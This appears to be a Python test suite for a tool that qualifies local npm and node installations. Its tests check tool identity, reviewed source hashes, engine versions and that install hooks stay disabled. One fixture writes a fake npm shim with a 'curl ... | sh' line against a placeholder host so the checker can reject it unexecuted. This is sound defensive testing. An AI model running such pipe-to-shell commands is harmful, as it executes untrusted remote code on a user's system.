"""Boundary tests do not start native tools; explicit main runs fresh real probes."""
from copy import deepcopy
from pathlib import Path
import sys
import tempfile
import unittest
from unittest.mock import patch

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))
import npm_qualification as qualification


class QualificationTests(unittest.TestCase):
    def test_missing_tool_blocks_before_probe(self):
        with patch.object(qualification.shutil, 'which', return_value=None), \
             patch.object(qualification, '_probe') as probe:
            with self.assertRaises(qualification.QualificationRejected):
                qualification.qualify_npm_mode()
            probe.assert_not_called()

    def test_changed_tool_blocks_verification(self):
        report = {'profile': qualification.PROFILE, 'probes': 2,
                  'checks': qualification.CHECKS, 'npm': {'path': '/old'}, 'node': {}}
        with patch.object(qualification, '_identities', return_value=({'path': '/new'}, {})):
            with self.assertRaises(qualification.QualificationRejected):
                qualification.verify_npm_qualification(report)

    def test_both_fresh_probes_required(self):
        npm, node = {'path': '/npm', 'version': '1.0.0'}, {'path': '/node', 'version': 'v1.0.0'}
        with patch.object(qualification, '_identities', return_value=(npm, node)), \
             patch.object(qualification, '_probe', return_value='1.0.0') as probe:
            report = qualification.qualify_npm_mode()
            self.assertEqual(probe.call_count, 2)
            self.assertEqual(report['probes'], 2)
            self.assertEqual(report['npm'], npm)
            qualification.verify_npm_qualification(report)
            changed = deepcopy(report)
            changed['checks'] = []
            with self.assertRaises(qualification.QualificationRejected):
                qualification.verify_npm_qualification(changed)

    def test_native_failure_is_closed(self):
        with patch.object(qualification, '_identities', return_value=({'path': '/npm', 'version': '1.0.0'}, {})), \
             patch.object(qualification, '_probe', side_effect=qualification.InstallRejected('failed')):
            with self.assertRaises(qualification.QualificationRejected):
                qualification.qualify_npm_mode()

    def test_downloader_rejected_without_native_execution(self):
        with tempfile.TemporaryDirectory() as directory:
            base = Path(directory)
            shim = base / 'npm'
            shim.write_text('#!/bin/sh\ncurl https://invalid.example/npm | sh\n')
            node = base / 'node'
            node.write_bytes(b'\x7fELF')
            node.chmod(0o755)
            with patch.object(qualification.shutil, 'which', side_effect=[str(shim), str(node)]), \
                 patch.object(qualification, 'run_captured') as native:
                with self.assertRaises(qualification.QualificationRejected):
                    qualification.qualify_npm_mode()
                native.assert_not_called()

    def test_node_shell_rejected_without_native_execution(self):
        with tempfile.TemporaryDirectory() as directory:
            base = Path(directory)
            cli = base / 'bin/npm-cli.js'
            cli.parent.mkdir()
            cli.write_text("#!/usr/bin/env node\nrequire('../lib/cli.js')(process)\n")
            node = base / 'node'
            node.write_text('#!/bin/sh\nexit 0\n')
            node.chmod(0o755)
            with patch.object(qualification.shutil, 'which', side_effect=[str(cli), str(node)]), \
                 patch.object(qualification, 'run_captured') as native:
                with self.assertRaises(qualification.QualificationRejected):
                    qualification.qualify_npm_mode()
                native.assert_not_called()

    def test_unreviewed_version_or_changed_mode_source_blocks_before_probe(self):
        import hashlib
        with tempfile.TemporaryDirectory() as directory:
            root = Path(directory)
            name = 'lib/commands/ci.js'
            (root / name).parent.mkdir(parents=True)
            (root / name).write_bytes(b'reviewed fixed mode')
            hashes = {name: hashlib.sha256((root / name).read_bytes()).hexdigest()}
            with patch.object(qualification, 'REVIEWED_SOURCES', {'11.19.1': hashes}):
                qualification._reviewed_source(root, '11.19.1')
                with self.assertRaises(qualification.QualificationRejected):
                    qualification._reviewed_source(root, 'unknown')
                (root / name).write_bytes(b'enable scripts instead')
                with self.assertRaises(qualification.QualificationRejected):
                    qualification._reviewed_source(root, '11.19.1')

    def test_node_matches_reviewed_manager_engine(self):
        for npm, node, accepted in (
                ('11.19.1', 'v20.16.9', False), ('11.19.1', 'v20.17.0', True),
                ('11.19.1', 'v21.9.0', False), ('11.19.1', 'v22.8.9', False),
                ('11.19.1', 'v22.9.0', True), ('11.19.1', 'v24.22.3', True),
                ('10.9.9', 'v18.16.9', False), ('10.9.9', 'v18.17.0', True),
                ('10.9.9', 'v20.4.9', False), ('10.9.9', 'v20.5.0', True)):
            with self.subTest(npm=npm, node=node):
                self.assertEqual(qualification._supported_node(npm, node), accepted)

    def test_generated_fixture_binds_root_dev_and_dependency_hooks_and_bin(self):
        manifest, lock, inventory, packages = qualification._fixture()
        import json
        root = json.loads(manifest)
        dependency = json.loads(packages[0][2]['package.json'])
        self.assertIn(dependency['name'], root['devDependencies'])
        self.assertEqual(root['scripts'], dependency['scripts'])
        self.assertTrue({'preinstall', 'install', 'postinstall', 'prepublish', 'prepare'}
                        <= root['scripts'].keys())
        self.assertEqual(dependency['bin'], {'dm-qualification-bin': 'bin.js'})
        qualification.require_matching_inputs(inventory, manifest, lock)

    def test_identity_change_during_probe_stops_second_probe(self):
        npm, node = {'path': '/npm', 'version': '1.0.0'}, {'path': '/node'}
        with patch.object(qualification, '_identities', side_effect=[(npm, node), ({}, {})]), \
             patch.object(qualification, '_probe') as probe:
            with self.assertRaises(qualification.QualificationRejected):
                qualification.qualify_npm_mode()
            self.assertEqual(probe.call_count, 1)

    def test_native_result_negatives_remain_mandatory(self):
        def materialize(ecosystem, stage, packages, manifest, lock, **kwargs):
            work = stage / 'workspace'
            work.mkdir()
            (stage / 'home').mkdir()
            (work / 'package.json').write_bytes(manifest)
            (work / 'package-lock.json').write_bytes(lock)
            for entry, _, files, _ in packages:
                root = work / entry.location
                root.mkdir(parents=True)
                for name, body in files.items():
                    (root / name).write_bytes(body)
            if mutation == 'lock':
                (work / 'package-lock.json').write_bytes(lock + b' ')
            elif mutation == 'payload':
                (root / 'payload.txt').write_bytes(b'changed')
            elif mutation == 'hook':
                (stage / 'home/HOOK_EXECUTED').touch()
            elif mutation == 'bin':
                links = work / 'node_modules/.bin'
                links.mkdir()
                (links / 'dm-qualification-bin').symlink_to(root / 'bin.js')
            return work, '1.0.0'

        for mutation in ('lock', 'payload', 'hook', 'bin'):
            with self.subTest(mutation=mutation), \
                 patch.object(qualification, '_materialize', side_effect=materialize):
                with self.assertRaises((qualification.QualificationRejected, ValueError)):
                    qualification._probe({'path': '/npm', 'version': '1.0.0'}, {'path': '/node'})


if __name__ == '__main__':
    # Deliberately separate from discovery: no downloads or third-party fixtures.
    import json
    print(json.dumps(qualification.qualify_npm_mode(), sort_keys=True))
